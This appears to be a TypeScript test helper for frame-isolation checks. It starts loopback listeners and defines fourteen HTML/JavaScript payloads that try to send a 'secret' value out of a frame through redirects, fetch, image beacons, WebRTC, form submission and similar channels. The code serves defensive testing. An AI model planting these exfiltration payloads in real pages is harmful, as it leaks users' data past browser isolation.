// Loopback listeners that stand in for the outside world. Nothing contacts another computer.
import { createSocket } from 'node:dgram';
import { once } from 'node:events';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';

export interface Listeners { readonly arrived: string[]; readonly httpPort: number; readonly udpPort: number; close(): void }

/** Record every TCP connection, HTTP request, and UDP packet that arrives. */
export async function listen(): Promise<Listeners> {
  const arrived: string[] = [];
  const http = createServer((request, response) => { arrived.push(`http ${request.url}`); response.end('ok'); });
  http.on('connection', () => arrived.push('tcp'));
  const udp = createSocket('udp4');
  udp.on('message', () => arrived.push('udp'));
  http.listen(0, '127.0.0.1');
  udp.bind(0, '127.0.0.1');
  await Promise.all([once(http, 'listening'), once(udp, 'listening')]);
  return { arrived, httpPort: (http.address() as AddressInfo).port, udpPort: udp.address().port, close: () => { http.closeAllConnections(); http.close(); udp.close(); } };
}

/** Every known way out of a frame, as the body of a page. `{{OUT}}` is a listener's address. */
export const WAYS_OUT: Readonly<Record<string, string>> = {
  location: '<script>location.href = "{{OUT}}?d=secret"</script>',
  'link click': '<a id="out" href="{{OUT}}?d=secret">out</a><script>document.getElementById("out").click()</script>',
  redirect: '<script>location.href = "/hop?to=" + encodeURIComponent("{{OUT}}?d=secret")</script>',
  'meta refresh': '<meta http-equiv="refresh" content="0;url={{OUT}}?d=secret">',
  webrtc: '<script>const c = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:{{UDP_PORT}}" }, { urls: "turn:127.0.0.1:{{HTTP_PORT}}?transport=tcp", username: "secret", credential: "x" }] }); c.createDataChannel("out"); c.createOffer().then((offer) => c.setLocalDescription(offer))</script>',
  preconnect: '<link rel="preconnect" href="{{OUT}}">',
  'form submission': '<form id="form" action="{{OUT}}"><input name="d" value="secret"></form><script>document.getElementById("form").submit()</script>',
  fetch: '<script>fetch("{{OUT}}?d=secret", { mode: "no-cors" }).catch(() => {})</script>',
  websocket: '<script>try { new WebSocket("ws://127.0.0.1:{{HTTP_PORT}}/out") } catch {}</script>',
  image: '<script>new Image().src = "{{OUT}}?d=secret"</script>',
  'window.open': '<script>window.open("{{OUT}}?d=secret")</script>',
  'top navigation': '<script>try { top.location.href = "{{OUT}}?d=secret" } catch {}</script>',
  prefetch: '<link rel="prefetch" href="{{OUT}}?d=secret">',
  'nested frame': '<iframe src="{{OUT}}?d=secret"></iframe>',
};
/** The ways that do work without the two policies, which shows that the test can see a leak. */
export const OPEN_WITHOUT_POLICIES = ['location', 'link click', 'redirect', 'meta refresh', 'webrtc', 'preconnect'] as const;

/** Point a page body at these listeners. */
export function aim(body: string, { httpPort, udpPort }: Listeners): string {
  return body.replaceAll('{{OUT}}', `http://127.0.0.1:${httpPort}/out`).replaceAll('{{HTTP_PORT}}', String(httpPort)).replaceAll('{{UDP_PORT}}', String(udpPort));
}
